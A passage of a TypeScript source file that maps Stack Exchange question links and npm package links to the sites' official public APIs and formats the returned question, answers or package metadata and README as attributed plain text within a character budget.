  finish(bodies: Record<string, string | undefined>, maxChars: number): { text: string; title: string } | null;
}

/** The sites that answer a server with a bot check but publish an official API. */
export function routeAdapter(rawUrl: string): Adapter | null {
  let u: URL;
  try { u = new URL(rawUrl); } catch { return null; }
  if (u.protocol !== "https:" && u.protocol !== "http:") return null;
  const host = u.hostname.toLowerCase().replace(/^www\./, "");
  if (/^(?:stackoverflow|serverfault|superuser|askubuntu|stackapps)\.com$|^(?:meta\.)?stackoverflow\.com$|^mathoverflow\.net$|^[a-z0-9-]+(?:\.meta)?\.stackexchange\.com$/.test(host)) {
    const q = /^\/(?:questions|q)\/(\d{1,12})(?:[/?#]|$)/.exec(u.pathname);
    return q ? { id: "stackexchange", host, site: host === "stackoverflow.com" ? "stackoverflow" : host, questionId: Number(q[1]) } : null;
  }
  if (host === "npmjs.com") {
    const m = /^\/package\/((?:@[a-z0-9~][a-z0-9._~-]*\/)?[a-z0-9~][a-z0-9._~-]*)(?:\/v\/([0-9][0-9A-Za-z.+-]{0,60}))?\/?$/i.exec(u.pathname);
    return m ? { id: "npm", name: m[1].toLowerCase(), version: m[2] ?? "latest" } : null;
  }
  return null;
}

const SE_API = "https://api.stackexchange.com/2.3";
const num = (v: unknown): number => (typeof v === "number" && Number.isFinite(v) ? v : 0);
const str = (v: unknown): string => (typeof v === "string" ? v : "");
const day = (epochSeconds: unknown): string => (num(epochSeconds) ? new Date(num(epochSeconds) * 1000).toISOString().slice(0, 10) : "");
const jsonOf = (body: string | undefined): Record<string, unknown> | null => {
  if (!body) return null;
  try { const v: unknown = JSON.parse(body); return v && typeof v === "object" && !Array.isArray(v) ? (v as Record<string, unknown>) : null; } catch { return null; }
};

/** A question and its best answers (accepted first, then by votes) from the Stack Exchange API. */
export function formatStackExchange(question: unknown, answers: unknown, maxChars: number): { text: string; title: string } | null {
  const q = rec(arr(rec(question).items)[0]);
  if (typeof q.question_id !== "number") return null;
  const title = decodeEntities(str(q.title));
  const site = /^https?:\/\/([^/]+)/.exec(str(q.link))?.[1]?.replace(/^www\./, "") ?? "stackoverflow.com";
  const licence = str(q.content_license) || "CC BY-SA";
  const owner = decodeEntities(str(rec(q.owner).display_name));
  const list = arr(rec(answers).items).map(rec).filter((a) => typeof a.answer_id === "number")
    .sort((a, b) => Number(b.is_accepted === true) - Number(a.is_accepted === true) || num(b.score) - num(a.score)).slice(0, 5);
  const tags = arr(q.tags).map(String).slice(0, 8).join(", ");
  const head = [
    `Stack Exchange question ${q.question_id} on ${site}: ${title}`,
    `URL: ${str(q.link)}`,
    ...(tags ? [`Tags: ${tags}`] : []),
    `Asked${owner ? ` by ${owner}` : ""}${day(q.creation_date) ? ` on ${day(q.creation_date)}` : ""}. Score ${num(q.score)}, ${num(q.answer_count)} answer${num(q.answer_count) === 1 ? "" : "s"}${q.is_answered === true ? ", answered" : ""}${num(q.view_count) ? `, ${num(q.view_count).toLocaleString("en-US")} views` : ""}.`,
    `Source: the Stack Exchange API. User contributions are licensed ${licence}; credit the authors and link the question.`,
  ];
  // The question may take up to 40% of the budget, then every answer shares what is left.
  const qBudget = Math.max(800, Math.floor(maxChars * 0.4));
  const questionText = richHtmlToText(str(q.body), qBudget);
  const used = head.join("\n").length + questionText.length + 40;
  const each = list.length ? Math.max(600, Math.floor((maxChars - used) / list.length)) : 0;
  const parts = [...head, "", "Question:", questionText];
  list.forEach((a, i) => {
    const by = decodeEntities(str(rec(a.owner).display_name));
    const text = richHtmlToText(str(a.body), 60_000);
    parts.push("", `Answer ${i + 1} (${a.is_accepted === true ? "accepted, " : ""}score ${num(a.score)}${by ? `, by ${by}` : ""}${day(a.creation_date) ? `, ${day(a.creation_date)}` : ""}):`, text.length > each ? `${text.slice(0, each)}\n[... answer cut at ${each} characters; the full answer is at ${str(q.link)}]` : text);
  });
  if (!list.length) parts.push("", num(q.answer_count) ? "Answers: the API returned none for this question." : "Answers: none yet.");
  return { text: parts.join("\n"), title };
}

const gitUrl = (v: unknown): string => {
  const raw = typeof v === "string" ? v : str(rec(v).url);
  return raw.replace(/^git\+/, "").replace(/^git:\/\//, "https://").replace(/^ssh:\/\/git@/, "https://").replace(/\.git$/, "");
};
const bytes = (n: number): string => (n >= 1_048_576 ? `${(n / 1_048_576).toFixed(1)} MB` : n >= 1024 ? `${Math.round(n / 1024)} kB` : `${n} B`);

/** A package page from the npm registry's version document (+ weekly downloads and the README when they came). */
export function formatNpm(meta: unknown, readme: string | undefined, downloads: unknown, maxChars: number): { text: string; title: string } | null {
  const m = rec(meta);
  const name = str(m.name), version = str(m.version);
  if (!name || !version) return null;
  const deps = Object.entries(rec(m.dependencies)).map(([k, v]) => `${k}@${String(v)}`);
  const lic = typeof m.license === "string" ? m.license : str(rec(m.license).type);
  const maint = arr(m.maintainers).map((x) => str(rec(x).name)).filter(Boolean);
  const weekly = num(rec(downloads).downloads);
  const dep = str(m.deprecated);
  const lines = [
    `npm package ${name}`,
    `Version: ${version}`,
    ...(dep ? [`Deprecated: ${dep}`] : []),
    ...(str(m.description) ? [`Description: ${decodeEntities(str(m.description))}`] : []),
    ...(lic ? [`License: ${lic}`] : []),
    ...(str(m.homepage) ? [`Homepage: ${str(m.homepage)}`] : []),
    ...(gitUrl(m.repository) ? [`Repository: ${gitUrl(m.repository)}`] : []),
    ...(str(rec(m.bugs).url) ? [`Issues: ${str(rec(m.bugs).url)}`] : []),
    ...(arr(m.keywords).length ? [`Keywords: ${arr(m.keywords).map(String).slice(0, 12).join(", ")}`] : []),
    ...(maint.length ? [`Maintainers: ${maint.slice(0, 8).join(", ")}${maint.length > 8 ? `, and ${maint.length - 8} more` : ""}`] : []),
    `Dependencies: ${deps.length ? deps.slice(0, 20).join(", ") + (deps.length > 20 ? `, and ${deps.length - 20} more` : "") : "none"}`,
    ...(str(rec(m.engines).node) ? [`Node: ${str(rec(m.engines).node)}`] : []),
    ...(num(rec(m.dist).unpackedSize) ? [`Unpacked size: ${bytes(num(rec(m.dist).unpackedSize))}`] : []),
    ...(weekly ? [`Weekly downloads: ${weekly.toLocaleString("en-US")}`] : []),
    `Pages: https://www.npmjs.com/package/${name}  https://registry.npmjs.org/${name.replace("/", "%2f")}`,
  ];
  const head = lines.join("\n");
  const room = Math.max(500, maxChars - head.length - 60);
  const body = readme ? `\n\nREADME (version ${version}):\n${readme.slice(0, room)}${readme.length > room ? `\n[... README cut; ${readme.length - room} more characters]` : ""}` : "\n\nREADME: not available from the registry's file service for this version.";
  return { text: head + body, title: `${name} ${version}` };
}

const npmPath = (name: string): string => name.replace("/", "%2f");

/** What to fetch for a route and how to turn it into text. Everything is a public, documented,
 *  key-free endpoint (api.stackexchange.com, registry.npmjs.org, api.npmjs.org, cdn.jsdelivr.net). */
export function adapterPlan(a: Adapter): AdapterPlan {
  if (a.id === "stackexchange") {
    const site = encodeURIComponent(a.site);
    return {
      id: a.id,
      requests: [
        { key: "question", url: `${SE_API}/questions/${a.questionId}?site=${site}&filter=withbody` },
        { key: "answers", url: `${SE_API}/questions/${a.questionId}/answers?site=${site}&filter=withbody&order=desc&sort=votes&pagesize=5`, optional: true },
      ],
      finish: (b, maxChars) => {
        const q = jsonOf(b.question);
        return q ? formatStackExchange(q, jsonOf(b.answers) ?? {}, maxChars) : null;
      },
    };
  }
  const at = `${a.name}@${a.version}`;
  return {
    id: a.id,
    requests: [
      { key: "meta", url: `https://registry.npmjs.org/${npmPath(a.name)}/${encodeURIComponent(a.version)}` },
      { key: "downloads", url: `https://api.npmjs.org/downloads/point/last-week/${npmPath(a.name)}`, optional: true },
      { key: "readme", url: `https://cdn.jsdelivr.net/npm/${at}/README.md`, optional: true },
    ],
    finish: (b, maxChars) => {
      const meta = jsonOf(b.meta);
      return meta ? formatNpm(meta, b.readme, jsonOf(b.downloads), maxChars) : null;
    },
  };
}
